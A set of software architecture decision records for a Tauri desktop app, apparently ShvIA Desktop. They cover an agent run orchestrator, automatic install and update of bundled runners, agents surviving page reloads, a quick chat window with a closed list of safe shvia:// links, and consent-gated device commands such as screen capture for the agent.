runner receives no ShvIA key by design, so its `Stop` hook emits a blocking
`stop_request` on the NDJSON line — the gate handshake with a new name — and the page
answers it after calling `POST /api/v1/code/orchestrate`. anna and Codex reach the same
endpoint from `turn_done`. One decider, three engines.

**Every decision names its decider and is persisted.** Rule, the profile, or you: on the
continuation line, in the panel's decisions list, in the summary, and as `code_turns`
rows. Numbers in the summary are collected from what passed through the cards, never
narrated by the agent.

### Alternatives rejected

- **A second chat reading the first.** Works as a prototype and becomes a mess: no
  state, no caps, no audit. The proposal itself rejected it.
- **The orchestrator inside the runner, as a second `query()`.** Only Claude models, only
  for the Claude engine, and it would need the gateway key inside a process that must not
  hold it.
- **The rule classifier ported to the page in JS.** Three copies of one rule (page,
  runner, server) and a test suite that cannot share a corpus. One implementation, on
  the server, tested once.
- **Making the run survive a closed desktop.** That is another product, and it exists:
  a mission in `SHVIA-WORKSPACE`. The bridge to it is its own front (decided 19/08).

### Consequences

- The runner's `case "result"` has to be fixed first: it matches a subtype the SDK never
  emits, so today an API error ends a turn silently. With caps in play the silence would
  hide a ceiling (block B0 of the plan).
- A guard that errs toward the alarm: orchestrator timeout → rule → ASK goes to the
  human; a `stop_request` with no answer in 60 s ends the turn normally.
- The protocol document in SHVIA-CODE gains an optional event; `anna` itself does not
  change.
- **Shipped:** B0 in 1.4.39 — the runner's `case "result"` matches the subtypes the SDK
  emits; the two caps come out as `warn`, everything else that is not a clean `success`
  as `error`. Proved by reversal in `scripts/prova-montar-prompt.mjs` (four rules red
  before, 35 green after). Not run against a live login.
- **Shipped:** B1 in SHVIA-CODE `0.11.22`, merged 12/09/2026 — `stop_request` and its answer
  documented in `embedding.md`, optional per engine; `anna` unchanged. The `0.11.22` on top of
  the `0.11.21` that was written is the review's: the contract now says `last` keeps the
  **tail**, not the head, which is the same fact B2's 1.5.4 measured in the emitter.
- **Shipped:** B2 in 1.5.0 — `claude-runner/parada.mjs` (pure) + the `Stop` hook wired
  behind `--parada host`; caps behind `--teto-iteracoes` / `--teto-custo`. 11 tests under
  `node --test`, run by `prova:politica` so CI covers them without a workflow change.
  Not run against a live login.
- **Shipped:** B3 in 1.5.0 — `argumentos_da_run` in `code_bridge.rs` maps the page's
  `autonomy` object to the flags (3 tests) and the shim declares `recursos.run`. `cargo
  test` was not run in the environment that wrote it (no Tauri libraries); CI runs it.
- **In review:** B4 in SHVIA-WEB (`RunOrchestrator`, `POST /api/v1/code/orchestrate`,
  rule tier). 28 unit cases green there; the door's feature test runs in that repo's CI.
  One refinement the block forced on D3: a request for permission to proceed is not a
  decision — the classifier itself tells "posso seguir?" from "(a) ou (b)?", because the
  Run's policy stops on ASK where `loop-work` continues by policy.
- **In review:** B5 in SHVIA-WEB ([#114](https://github.com/samirhvbr/shvia-web/pull/114)) — the
  state machine (`code-run.js`, pure; every row of §4.3 executed in Node), the screen
  (Autonomia pill, run bar, orchestrator lines, gate card with three exits, summary) and the
  `run`/`decision` rows of the transcript. Built on the owner's five answers of 10/09/2026;
  two of them differ from the recommendation: Q2 (the third exit exists) and Q3 (US$ 10).
- **In review:** B6 in SHVIA-WEB ([#120](https://github.com/samirhvbr/shvia-web/pull/120), the model tier, stacked on #110; [#121](https://github.com/samirhvbr/shvia-web/pull/121),
  the Orquestrador pill and the project pin, stacked on #114). The profile decides only where
  the rule stopped on a question or a handoff; every failure falls on the human signed by the
  rule; each consultation is an `inference_requests` row with `origin = code-orch` (D4). No
  default profile (Q5): the pill starts on the rule.
- **In review:** B7 in SHVIA-WEB ([#122](https://github.com/samirhvbr/shvia-web/pull/122), stacked on #121) — the
  Histórico shows a run as one group inside its session, with the end row's numbers (the
  summary card's, never recomputed); a run without an end row says so instead of showing
  zeros, and the session keeps counting every turn.
- **Not validated:** a real run on a real engine (B9), and B8 onwards. Each block adds its
  line here as it ships, as ADR-033 did.

---

## ADR-035 — The desktop may have screens of its own

- **Date:** 23/09/2026 · **Status:** **Accepted**, by the owner's answer on the decision panel
  ("Pode ter telas próprias")

### Context

ADR-002 made the desktop a thin shell: the window navigates the server, and the UI is
SHVIA-WEB's. It left "Forma B" as an optional evolution *for desktop-only screens*. Since then
the desktop grew things only it can do: the engines and their runners, the Claude Code
accounts, the tray, the diagnostics. Every one of them that needed a screen got it **in
SHVIA-WEB**, behind feature detection (`Ponte.tem(...)`). The Code mode panel, the Claude login
and the accounts screen all live there. The desktop's own UI is the local shell (the splash,
the offline state, the server form in `src/` and `index.html`) plus native dialogs.

That costs twice. A desktop-only screen needs a web release to change. And it cannot work when
the server cannot be reached, which is exactly when a screen about diagnostics or the server
address is needed. The question put to the owner was "identical to the web, extras only in what
is local" or "screens of its own".

### Decision

**The desktop may have screens of its own**, in its local shell: `src/`, served by the app
itself, never by the server. The default for where a new screen goes:

- About **this machine** (the engines and runners, the accounts' directories, the server
  address, diagnostics, logs, anything that must work offline): a candidate for the desktop.
- About **the account's data on the server**: SHVIA-WEB, still the one UI for that data.

It is a default, not a ban. A screen that needs the server can still live here when there is a
reason, and the reason is written down with it.

### Consequences

- **Nothing that exists moves because of this ADR.** The Code mode panel, the login and the
  accounts screen stay in SHVIA-WEB. Moving one is a decision of its own, because two UIs for
  one thing have to be kept in step.
- A local screen talks to Rust through Tauri commands from the local origin
  (`tauri://localhost`), which a remote page cannot reach. Its CSP and capabilities are the local
  shell's (`tauri.conf.json`). `window.__shviaCode` stays the contract for what the web draws.
- A local screen ships with the desktop's release cycle. Its text is product copy, in
  Portuguese, like the rest of the interface.

### Alternatives

- **Identical to the web, extras only in what is local** (the other option on the panel): one
  UI, but every desktop-only screen then waits for a web release and for the server to answer.
- **Forma B for everything** (the alternative ADR-002 rejected): a full client over `/api/v1`,
  with two UIs for all of it. Not what was asked.

---

## ADR-036 — The app keeps the installed runners current

- **Date:** 25/09/2026 · **Status:** **Accepted**, by the owner's answer in the session
  ("App atualiza sozinho")

### Context

The app updates itself (ADR on the updater); the runners it drives do not. They live outside the
app, where their installers leave them (`~/.local/share/shvia-*-runner`, or `$XDG_DATA_HOME`;
`%LOCALAPPDATA%\shvia-*` on Windows), and changed only when someone ran an installer. Measured on
the owner's machine on 25/09/2026, with the app at 1.6.58:

- `codex-runner` **1.4.34**, from 09/09. It did not know `--modelos`, so the Codex engine listed
  no model and no effort and locked both selectors ("Atualize o codex-runner para listar os
  modelos"). The app could not have fixed it: it shipped only the Claude runner.
- `claude-runner` from **21/08**, a month of fixes behind the app that drove it.

Not the first time: in 1.5.15 the same doc measured an installed runner at 1.4.20 against the
repository at 1.5.14. The answer then was to make a reinstall complete, not to make it happen.

### Decision

The app ships both runners (`bundle.resources`), and at every start, in the background, compares
each installed runner with the one it brought (`src-tauri/src/code_bridge/atualizacao.rs`):

| installed | action |
|---|---|
| not installed | ~~nothing: the first install stays the "Instalar runner" button's, the user's consent~~ — **superseded by [ADR-040](#adr-040--the-app-installs-the-runners-it-needs-not-only-updates-them) (1.13.0): it installs** |
| older than the bundled one | reinstall, with the bundled installer, and a native notification |
| same version, different files | reinstall: the Codex runner changed 8 times with 7 bumps since 09/09 |
| newer | nothing: a runner installed by hand from a newer checkout is not downgraded |

The reinstall runs the same installer the button runs. The button and the start share one lock per
runner. The model catalogues wait for an install in progress. A session refuses to start on a runner
being rewritten, and says so.

### Consequences

- An app update now reaches the runners on the next start, with no terminal and no button.
- The start may run `npm ci` (Claude runner) in the background when the app brought a newer runner.
  The Claude runner's version follows the app's (it is one of the version carriers), so that is
  **once per app release**, on the first start after it. It never blocks the window, and a failure
  is one notification pointing at the button.
- **A failed reinstall keeps the runner that was there (1.38.13).** The table above compares the installed
  `package.json` and runner files, so it is only right if an install either completes or changes nothing.
  Until 1.38.13 it did neither: the installers copied the new files over the old install and then ran
  `npm ci`, which deletes `node_modules` first. An update that lost the network there left the new
  version with no Agent SDK; `--version` still answered, the next start found "same version, same
  files", and every Code turn died on the SDK import until the next app release. On Windows a first
  install that failed was stuck the same way, because the app finds that runner by its `.mjs`. Now
  `install.sh` and `install.ps1` assemble the install in `shvia-claude-runner.incoming`, run `npm ci`
  and the load proof there, and only then swap it in with two renames; any earlier failure leaves the
  old runner working at its old version, and the next start tries again.
- A developer who installs a runner from a branch keeps it while its version is higher than the
  app's. At the same version the app's copy wins, because equal numbers do not prove equal runners.

### Alternatives

- **Only warn** (offered in the same question): the app says the runner is behind and offers the
  button. Nothing changes without a click, and the machine that needed it most stayed behind for a
  month without anyone noticing.
- **Run the bundled runner directly, never an installed copy:** no drift at all, but the Claude
  runner needs `node_modules` (the Agent SDK) written somewhere outside the read-only bundle. That
  is an install anyway, under another name.

---

## ADR-037 — A reload does not stop the agent: the page lets go of it and the next page takes it back

**2026-11-07 (1.38.0).** The window alone is not an account boundary. A new
document proves the owner of its narrow dashboard Code token to
`GET /api/v1/code/desktop-owner` on its actual WebView origin. The native
client follows no redirects. Account and origin scope the agent's name,
input, list and replay. A new document must prove its owner again, and
queued replies/events check its nonce before the WebView evaluates them.
The shell retains the UI resume snapshot in memory under the same grant.
An explicit logout or a verified owner change clears old local state.
The current document can revoke its window even while a proof is pending.
A refreshed gateway token must prove the same account before the shell
will pass it to the agent.
Deploy the companion Web support before distributing this Desktop build.


- **Date:** 26/09/2026 · **Status:** **Accepted**, by the owner's request in the session ("mesmo
  que eu navegue em outros projetos, esse projeto não pare o que eu pedi … um reload na tela")
- **Supersedes:** the decision of 1.6.11 that a new document in the window ends its agent (the
  comment in `lib.rs`'s page-load hook and the ruler `documento_novo_na_janela_encerra_o_agente_dela`)

### Context

1.8.0 (PR #79, ex-#78) keeps one engine process per **session** of a window, so switching
project in Code mode stops killing the agent at work. A new document in the window still ended
every one of them: the reload menu, the offline bar, a language change (SHVIA-WEB's locale picker
calls `location.reload()`), a link to an admin page. The owner's complaint named the reload
explicitly.

1.6.11 had a reason: until then the agent outlived its page **with no owner**. Auto approval kept
editing files, and its stdout was eval'd into whatever page loaded next. Killing it removed both.
But the process was never the problem — the page losing sight of it was. And the page is where
the approvals, the queue, the Run and the record are decided; moving them into the shell would
mean a second implementation of the approval policy and the Run's reducer, in a process that has
no authenticated session to record a turn or ask the orchestrator.

### Decision

The shell keeps, per session, what a page needs to take the session back (`Registro` in
`code_bridge/sessao.rs`), and a new document **lets go of** the sessions whose page declared, at
spawn, that it re-attaches (`retomavel: true`, only for a named session):

| | before (1.6.11–1.8.1) | 1.8.2 |
|---|---|---|
| a new document starts in the window | every agent of the window is killed | resumable agents are detached and keep working; the others are killed |
| a line the engine prints | eval'd into the page | numbered and logged (8 MB per session); eval'd only while a page is attached |
| the next page | starts from nothing | `sessions()` lists them; `attach(sessao, desde)` replays the lines after `desde`, then goes live |
| a gate while no page is attached | — | waits: `anna` blocks on stdin for the decision and both runners hold it in a map, none with a deadline. A native notice after 15 s |
| an idle agent nobody came back for | — | ended after 10 minutes |
| an agent that ends while detached | — | its `exited` is kept 30 minutes for the next page |
| closing the window, quitting the app | ends every agent | unchanged |

The page is the one that decides again once it is back: it answers the gates that waited with the
same approval policy, answers or re-asks the Run's held stop, drains the queue, and records the
turn. What a page carries across the reload (the queue, the Run's state, the answer being
streamed, the cards waiting) is its own business, in SHVIA-WEB
(`docs/FRONTEND/MODO-CODE-SEGUNDO-PLANO.md`).

The two defects 1.6.11 closed stay closed:

- **Nothing is eval'd into a page that did not ask.** Detached, lines only go to the log. A page
  receives them after it calls `attach`, which needs the bridge token (only pages of
  `SERVER_HOSTS` have it) and only reaches the sessions of its own window.
- **No agent without an owner.** The next page of the window lists and shows every resumable
  agent, and can stop any of them. A page that never comes back leaves the agent working until
  it is idle, then it is ended; one waiting for a person produces a native notice; closing the
  window asks first, as before (`tem_sessao`).

### Consequences

- A reload, a locale change or a trip to an admin page no longer stops an agent at work. The
  engine keeps its context: the conversation continues where it was.
- Up to 8 MB of output per session is held in memory (8 sessions per window at most). Past it the
  oldest lines go, and the page is told (`lacuna`), because the record of that answer may be
  incomplete.
- While no dashboard is loaded, nothing answers a gate. An agent that needs a decision waits, and
  the person is told natively. An agent in "Auto" mode keeps going only as far as the engine's
  own policy allows it (the Claude runner decides reads and in-project edits itself).
- A page of an old SHVIA-WEB never declares `retomavel`, so its agents end on a reload as before.
- A navigation that becomes a download fires the start of a load and leaves the old page alive.
  The page recovers by checking, every few seconds, that its sessions are still attached, and
  re-attaching the ones that are not.

### Alternatives considered

- **Move the queue, the approvals and the Run into the shell** (what an analysis pasted into the
  session proposed): the page would only watch. It works without any page loaded, but it
  duplicates `approvalPlan` and the Run's reducer in Rust, and the shell cannot record a turn or
  ask `/orchestrate` without the web session's cookie. Two definitions of the approval policy is
  exactly what ADR-032 exists to prevent.
- **Keep the process and re-attach without a log:** every line printed during the reload would be
  lost, including a gate the new page would never see, so the agent would wait forever.
- **Keep ending the agent on a reload, and warn before reloading:** the reloads that matter do not
  ask (the offline bar, a locale change, the menu).

## ADR-038 — The quick window is the chat page in a small frame, and a `shvia://` link never runs anything

- **Date:** 28/09/2026 · **Status:** **Accepted** — queue item I3 (`atalho-rapido`), from the
  owner's comparison page with OpenClaw (the owner asked for it; the shape below is this ADR's)
- **Code:** `src-tauri/src/rapida.rs` (the window and the shortcut), `src-tauri/src/esquema.rs`
  (the links), `destino()` in `src/main.ts` (the shell's half of the path check)

### Context

OpenClaw's macOS app has a Quick Chat: a global shortcut shows a small native panel over any
app, the question goes to an agent, and the reply streams inside the panel
(`apps/macos/Sources/OpenClaw/QuickChatController.swift`). It also has an `openclaw://` scheme
whose `agent` route **runs** a message, with a confirmation dialog and a key for links without it
(`DeepLinks.swift`).

This app is a thin shell over the ShvIA web page (ADR-002). It has no chat of its own, no
session token (the login is the page's cookie), and no screen to show a reply in.

### Decision

**The quick window is another window of the page**, labelled `rapida`, built by the same
`build_shvia_window` as every other one, so it has the same navigation perimeter, the same
bridges and the same page hooks. Only its frame differs: 520×680, above the other apps, out of
the taskbar, on every workspace. It goes straight to `/chat` through the local shell
(`index.html?ir=/chat`, so the offline splash still applies).

| | OpenClaw | ShvIA Desktop |
|---|---|---|
| what shows | a native panel, reply embedded | the ShvIA chat page |
| where | the pointer's screen, centered, top at 22 % | the same |
| toggling | shows / hides, reuses the panel | the same; closing it also hides it |
| hides on losing focus | yes | **no** — the page's file picker takes the focus |
| Escape | dismisses | **the page's** — it closes the page's dialogs |
| shortcut | Option+Space, a recorder in settings | `Ctrl+Shift+Espaço`, 3 chords or off in the tray |
| a taken chord | the recorder warns | the tray says so; a notice when it is chosen |

**The quick window is not one of "the app's windows".** Everything that counts or picks them
(`rapida::normais`) leaves it out: the "last window closes to the tray" rule, the tray's "Abrir
o ShvIA", the second instance, the About menu, the macOS Dock. Hidden most of the time, it would
otherwise be the window those pick, and a click would show nothing. When the last real window is
destroyed, the quick window is destroyed too, so the app ends as it did before.

**A `shvia://` link reaches a closed list, and none of it runs anything:**

| link | effect |
|---|---|
| `shvia://`, `shvia://abrir` | the app comes forward |
| `shvia://rapida` | the quick window toggles |
| `shvia://chat`, `shvia://chat?q=…` | a new window at the chat, the text in the composer, **not sent** |
| `shvia://configuracoes/<secao>` | a new window with that settings section open |
| anything else | the app comes forward; the log gets the scheme and host only |

Any page, e-mail or message can carry a link, so it is a stranger's input. What makes the list
safe without a confirmation is that nothing on it acts: the prompt waits in the composer for the
person to read and send. **A route that would send, approve or run something does not enter this
list without a confirmation,** which is OpenClaw's answer for exactly that route. And the link
never chooses the server or the path: the window goes to the configured server
(`server.rs`), at a path built in Rust, and the shell accepts only `/chat` and `/chat?…`. A test
keeps the two sides written alike. Limits: a prompt over 8 000 characters is refused whole, and
links open at most one window every 2 s.

**On Wayland there is no global shortcut to take.** The protocol has none. The plugin grabs
through XWayland, which only sees keys while an X11 app has focus. The tray says so, and the way
is the system's own shortcut settings bound to `xdg-open shvia://rapida`. That is also why
`rapida` is a route.

### Consequences

- The quick window is a full ShvIA page, so SHVIA-WEB's narrow layout is what shows in it. A
  layout made for it (only the composer until there is an answer) is SHVIA-WEB work, and would
  be keyed on the window, not on a parameter the page could be sent by a link.
- A Code session started in the quick window keeps running while it is hidden (it is hidden, not
  closed; ADR-037's rules apply unchanged).
- Over a **fullscreen** macOS app the window may not show: that takes an `NSPanel` with the
  full-screen-auxiliary behavior, which Tauri's window does not offer. OpenClaw's panel is native
  for this reason.
- The plugins are pinned to a tauri line (`~`). They were on 2.10 (`~2.3.2`, `~2.4.10`) because their
  next minors need tauri 2.12, which brings the Windows crates measured breaking the build ALONE
  (1.6.49). **Moved on 02/10/2026 (1.12.2):** tauri 2.12.0, the two plugins (`~2.4.0`, `~2.5.0`) and the
  Windows pair (`webview2-com` 0.39, `windows` 0.62) went up together, with no code change; the
  Windows clippy (cross-compiled) and the Linux tests pass here and macOS passes in CI. The Windows
  bridge has still not run on a Windows machine (the owner's validation script covers it).
- The scheme is registered by the installers (`.deb`, `.rpm`, MSI, NSIS, the macOS bundle). An
  AppImage registers itself at start (`register_all`), since nothing installed it.

### How to check it (only step 4 was done on a running app, and on Linux)

1. `Ctrl+Shift+Espaço` over another app → the window shows on that screen; again → it hides;
   click another app, press it → it comes forward (it does not hide).
2. Attach a file in the quick window → the picker opens and the window stays.
3. Tray → "Atalho da janela rápida" → choose "Alt+Espaço" on Windows → the tray reports it is in
   use, and a notice says so.
4. `xdg-open 'shvia://chat?q=resuma%20isto'` (Linux), `start shvia://chat?q=oi` (Windows),
   `open 'shvia://chat?q=oi'` (macOS) → a new window at the chat, the text in the composer, not
   sent. `shvia://configuracoes/github` → the GitHub settings pane. On Linux,
   `scripts/medir-links.sh` does this by itself, and checks that the quick window opens centered
   (until 1.50.8 it did not, the first time). Until 1.50.7 a link that opens a window froze the
   app there: it arrives on the D-Bus thread, and restoring the window from that thread waited for
   the main one, which waited for it. So a link and a second start are served on the main thread.
5. With "Fechar mantém rodando" off, open the quick window, then close the main window → the app
   ends (it does not keep running with the quick window hidden).

### Alternatives considered

- **A native quick window with its own chat:** the shell would need a session token and its own
  chat client — a second ShvIA, and exactly what ADR-002 declined.
- **Open the quick question in the main window:** switching the person's main window to a new
  conversation loses what was on it; a small window over the current app is the point.
- **A link that sends the prompt, with a confirmation:** nothing asked for it, and a confirmation
  is what people learn to click through. Filling the composer gets the same result with the
  person's own Enter as the confirmation.

## ADR-039 — The agent may ask this machine for four things, behind a tray switch the page cannot reach

- **Date:** 01/10/2026 · **Status:** **Accepted** — queue item I4 (`aparelho-no`), the desktop half,
  from the owner's comparison page with OpenClaw. The owner chose the command set ("base + screen,
  with consent") on 01/10.
- **Code:** `src-tauri/src/code_bridge/aparelho.rs` (the commands and their consent), `tray.rs`
  (the switch), `dialogos.rs` (`pick_files_titulo`), `shim.rs` (`aparelho`, `aparelhoStatus`,
  `recursos.aparelho`)

### Context

OpenClaw pairs devices as **nodes**: a phone or a computer declares commands (`camera.*`,
`location.get`, `system.notify`, `screen.snapshot`, `system.run`…) and the agent invokes them. Its
policy has three layers: the node declares, an operator approves the declared surface, and a
platform allowlist caps it. A short list is allowed by default (`system.notify`, `device.info`), and
privacy-heavy commands (`camera.snap`, `screen.record`) need an explicit, persistent opt-in
(`docs/nodes/command-policy.md`).

In ShvIA the agent runs on the server and this app is a window onto the page (ADR-002). The page
already reaches native notifications (`notify`), files the person picks (`pickFiles`) and saving
(`saveFile`) through the bridge, for its own features. Nothing lets the **agent** ask for them, and
nothing on this machine distinguishes "the page wants a file" from "the agent wants a file".

### Decision

**One bridge action, `aparelho(comando, motivo, args)`, and four commands:**

| command | what the agent gets | asks the person |
|---|---|---|
| `device.info` | OS, architecture, app version, Linux session type | no — nothing that identifies anyone |
| `system.notify` | a native notification shown (`{titulo, texto}`) | no |
| `files.pick` | the files the person picks, as bytes, as `pickFiles` | **the picker is the consent**; its title says the agent asked, and why |
| `screen.snapshot` | the whole screen as PNG, up to 10 MB | **a native dialog every time**; no "always allow" |

**Three gates, none on the page:**

1. **A tray switch, "Comandos de aparelho para o agente", off by default.** It lives in `tray.json`,
   which no bridge action writes, so a script on the page — the XSS actor the bridge already
   defends against — cannot turn it on. Off, every command answers `codigo: 'desligado'`, and
   `aparelhoStatus()` lets the page say why instead of letting the agent fail silently. Only a
   literal `true` in the file turns it on.
2. **A closed list.** Any other name is refused before anything runs (`comando_desconhecido`).
3. **Consent where the command takes something,** shown in Rust. The capture dialog quotes the
   agent's reason **as the agent's, unverified** words: the reason is text the agent wrote, and
   shown bare it would let a prompt injection argue in the app's voice. It also says the image goes
   to the ShvIA server.

**The capture uses each platform's own mechanism, with no library.** `xcap` 0.9.8 would bring
PipeWire and xcb to Linux and a second `windows` crate to Windows for one command.

- **Linux:** the XDG desktop portal (`org.freedesktop.portal.Screenshot`) over `zbus`, already in
  the tree. On X11 the window is passed as the dialog's parent (`x11:<id>`). Measured on GNOME 48
  (01/10/2026): an empty parent fails at once (response 2 in 0.01 s); with the window's id GNOME
  shows its own "share" dialog, and after the click the PNG arrived (1 066 705 bytes, 8.7 s with
  the click). GNOME saves it as `~/Pictures/Screenshot.png`, a fixed name in the person's folder,
  so the file is deleted once read. On Wayland there is no parent handle without `xdg-foreign`, so
  the portal is asked **interactively** (GNOME's Shell picker, which needs no parent and lets the
  person choose the area) — **not measured**, this machine runs X11.
- **macOS:** `/usr/sbin/screencapture -x -t png` into a temporary file, deleted after reading.
  macOS asks for the Screen Recording permission the first time; denied, the image holds only the
  wallpaper and the menu bar. **Not measured**: no Mac here; CI compiles it.
- **Windows:** PowerShell and .NET's `CopyFromScreen` over the whole virtual screen, into a
  temporary file, deleted after reading. **Not measured**: CI compiles it; no Windows machine has
  run it.

### What this ADR does not do

- **The round trip is SHVIA-WEB's** (SHVIA-WEB #454): a tool there pauses the turn, asks the page,
  waits for the answer and continues. The contract it builds on is the table above,
  `aparelhoStatus()` and the error codes (`desligado`, `recusado`, `expirou`,
  `comando_desconhecido`, `argumento_invalido`, `grande_demais`, `indisponivel`, `falhou`).
- **Camera, location and clipboard stay out.** A desktop WebView has no reliable location, the
  camera is the page's own `getUserMedia` (ADR-008), and the clipboard was left out by the owner's
  choice.
- **No persistent "always allow" for the screen.** A dialog people learn to click through is not
  consent; one per capture is the cost of the most private command.

### A request has a ceiling of its own (1.12.3)

The server stops waiting after `prazo_s` (SHVIA-WEB `config('agent.aparelho.prazo_s')`: 180 s for
`files.pick` and `screen.snapshot`) and the agent moves on, but a native dialog cannot be closed from
outside: it stays on screen. Found reading the other half (SHVIA-WEB #454) against this one: a person
who walked away and comes back would click "Capturar a tela" for a request nobody is waiting for, and
their screen would be captured and posted for nothing. So the desktop keeps its own clock, from the
moment the request arrives: `PRAZO_DO_PEDIDO` = **170 s**. Past it, the click does nothing and the
answer is `expirou`: the capture is not taken when the dialog is answered late, a capture that finishes
late (GNOME's portal dialog waits for the person too) is dropped on the desktop, and the picked files
are not read. The capture dialog says the request is valid for about 3 minutes.

**The ceiling has to stay below the server's `prazo_s`** or it protects nothing; a test holds the
relation to 180 s, written down here because the number lives in the other repository. If SHVIA-WEB
changes those deadlines, this one moves with them.

**A pick made in time can still run out while it is prepared (1.46.9).** Until 1.46.8, `files.pick`
checked the ceiling once, when the person confirmed the picker. After that the desktop read and
encoded up to 30 files of up to 10 MB and replied with all of them, however long that took. A choice
made a second before the ceiling could reach the page after the agent had stopped waiting.
`preparar_selecao` (`dialogos.rs`) now checks the same deadline (`inicio + teto`, from `aparelho`):

- before each file's read starts;
- once more after the last file, right before the success reply.

Past it, the rest of the selection is not read, everything already prepared is dropped, and the one
answer is `expirou`, with only `erro` and `codigo`: no name, no size, no byte, no `skipped` line. Its
sentence says what is true at that moment: nothing read, reading interrupted and the part read
discarded, or everything read and discarded. In every case it says that nothing was sent. The
picker's last folder is remembered only for a selection that was sent. This is the late-discard rule
the screen capture already had (a capture that finishes past the ceiling is dropped on the desktop).
The person's cancel, the 10 MB and 30-file limits, and the chat's own attachment picker (`pickFiles`,
the same picker with no deadline) are unchanged.

**The page can say how long is really left (`restante`, 1.12.3).** A fixed 170 s from the moment the
request reaches the bridge leaves a margin of `10 s − latency`, not a guarantee: the server's clock
starts at its emit, ours when the page hands the request over (pointed out when the two halves were
read against each other, and corrected on the SHVIA-WEB side too). So `aparelho(comando, motivo, args,
restante)` takes a fourth argument, an integer in seconds: the page computes it as the request's
`prazo_s` minus what the page already spent minus 10 s for the stream's delivery, which it cannot
measure. The desktop's ceiling for that request is **the smaller of `restante` and 170 s**, counted
from the bridge. `restante` of 0 or less answers `expirou` before any dialog, picker or command
opens (the page already does the same, this is the shell not trusting that it does); **absent, or
anything that is not an integer, means 170 s**: the stricter-or-equal side, never a longer wait. A
shell older than 1.12.3 ignores the argument, so the page can send it already. The capture dialog
says the actual time (`cerca de 3 minutos` on a fresh request, seconds when little is left).

### Consequences

- The tray grows one item. It is on the menu itself, not in a submenu: it is the gate on what the
  agent can do on this machine.
- A capture shows two dialogs on GNOME: ours (why) and GNOME's (what). Both are consent, at
  different layers, and neither can be skipped from the page.
- `device.info` deliberately omits the host name, the user name and every path.

### How to check it on a running app (Linux X11 done on 01/10; Wayland, macOS and Windows not yet)

Until SHVIA-WEB's tool exists, call the bridge from the page's developer console
(`window.__shviaCode`), on the app's own window:

1. `__shviaCode.aparelhoStatus()` → `{ligado: false, comandos: [4 names]}`.
   `__shviaCode.aparelho('device.info')` → rejected with `codigo: 'desligado'`.
2. Tray → "Comandos de aparelho para o agente" on → `aparelhoStatus().ligado` is `true`, and
   `aparelho('device.info')` answers the OS, the architecture and the version.
3. `aparelho('system.notify', '', {texto: 'teste'})` → a native notification.
4. `aparelho('files.pick', 'o log do erro')` → the picker opens titled "O agente do ShvIA pediu
   arquivos: o log do erro"; cancel → `{files: [], canceled: true}`.
5. `aparelho('screen.snapshot', 'ver o erro')` → our dialog quotes the reason (and says the request is
   valid for about 3 minutes; leave it open past 170 s, click "Capturar a tela" → `expirou`, nothing taken); "Recusar" →
   rejected with `recusado` and nothing captured. Again, "Capturar a tela" → on GNOME its own
   dialog; Share → `{mimeType: 'image/png', dataBase64, tamanho}`. On macOS the first capture asks
   for Screen Recording; on Windows nothing else is asked. Nothing is left in `~/Pictures`, the
   temporary folder or the Desktop.

### Alternatives considered

- **Expose `notify` and `pickFiles` to the agent as they are:** the page could not tell the person
  that the agent asked, and nothing on the machine could turn the agent off.
- **A switch in the page's settings:** the page is the actor the switch guards against.
- **A capture library (`xcap`):** the dependency weight above, for one command.

---

## ADR-040 — The app installs the runners it needs, not only updates them

- **Date:** 06/10/2026 · **Status:** **Accepted**, by the owner's words in the session: *"temos que ter sim a
  instalação de apps necessários, como ai-memory, claude-runner e etc, senão o usuário vai ficar se batendo sem
  entender o que está havendo"*. Supersedes the first row of the table in [ADR-036](#adr-036--the-app-keeps-the-installed-runners-current).

### Context

ADR-036 made the app keep **installed** runners current and left the first install to the "Instalar runner"
button, "the user's consent". The cost of that row, measured on 06/10/2026: the owner updated the app on a second
machine to the latest version, picked the Code mode and the Claude Code engine, and found the **account selector
empty and the model catalogue empty**. The `claude-runner` had never been installed there, the app had never said
so, and the only hint was a sentence pointing to a button in another screen (Settings → Motor Claude Code). The
person was left guessing what was wrong with an engine the app itself offered. The same ADR had measured the
mirror case eleven days earlier: a machine that did have the runner, a month behind.

An engine the app lists in its own selector is not "something nobody set up": it is a part of the app that arrived
without its dependency.

### Decision

At every start, in the background, after the check ADR-036 already did, a runner the app brought that the machine
**does not have anywhere** is installed with the bundled installer — the same one the button runs, under the same
per-runner lock (`code_bridge/atualizacao.rs`).

| the machine has | the start does |
|---|---|
| no runner of this engine, Node 18+ present | installs; a notification says it started (≈110 MB download, ≈280 MB on disk) and another says it ended |
| no runner, no usable Node | nothing can install; **one** notification, per runner and per app version, says Node is needed and that the app installs by itself once it is there |
| no runner, `SHVIA_RUNNERS_AUTO=0` | nothing, and nothing is said: the person turned it off |
| a runner in a folder the installers do not use (a developer's checkout on PATH) | nothing: the app installs what is **missing**, never over what someone put there on purpose |
| the app's own install, older or different | updates (ADR-036, unchanged) |
| an install that failed | tried again at every start (it may have been the network); the failure is told **once** per app version, the retry runs without announcing itself, and a success after a failure is told |

`engineStatus` now answers `installing: true` while the app installs or updates the runner, so the page can say
"installing" instead of "not installed" in the minutes after a first start.

### What this does NOT do

- **It does not install Node.** A machine without Node is told, in words, once. The installer needs Node and so does
  the engine.
- **It does not log anyone in.** `claude login` / `codex login` stay the person's: the app installs the engine, the
  account is theirs.
- **It does not touch `ai-memory`.** The owner named it in the same sentence, but there is no `ai-memory` component
  in this app today (the only trace is `mem.shvia.org` in the page's host allowlist); what the owner means by it, and
  where it would be installed (each Claude account's hooks, a CLI), is a separate question.
- **It does not bundle the runner's `node_modules`.** Measured on 06/10/2026: the installed runner is 276 MB, 230 MB of
  it the Agent SDK's native binary for one OS and architecture. Bundling it would add that to every package of every
  platform, for a package that is about 80 MB (ADR-036 had already refused this).

### Consequences

- A first start after installing or updating the app may download ≈110 MB in the background and run `npm ci`
  (measured: **4 s** from an empty home on this machine's connection, **276 MB** on disk, and the installed runner
  answers `--version`). That is why the start says so, and why `SHVIA_RUNNERS_AUTO=0` exists: a metered connection is
  the person's to protect.
- The consent ADR-036 protected is not gone, it moved: the person consents by installing a ShvIA that offers the
  engine, and the app tells them what it does with that. Anyone who disagrees has the switch.
- A Linux package (pacman, deb) cannot do this at install time: its scripts run as root and must not write the
  user's `~/.local` or run `npm`. The start, which runs as the user, is the right place; the package only declares
  Node as optional and says so after installing.
- A developer testing the first-install path (the Windows runbook, item 7.2) sets `SHVIA_RUNNERS_AUTO=0` first, or
  the app installs before they can see the missing-runner message.

### Alternatives

- **Keep ADR-036 and add a button in the Code panel.** Cheaper, and it keeps the click as consent; the owner chose
  not to: the person should not have to find the problem in order to fix it.
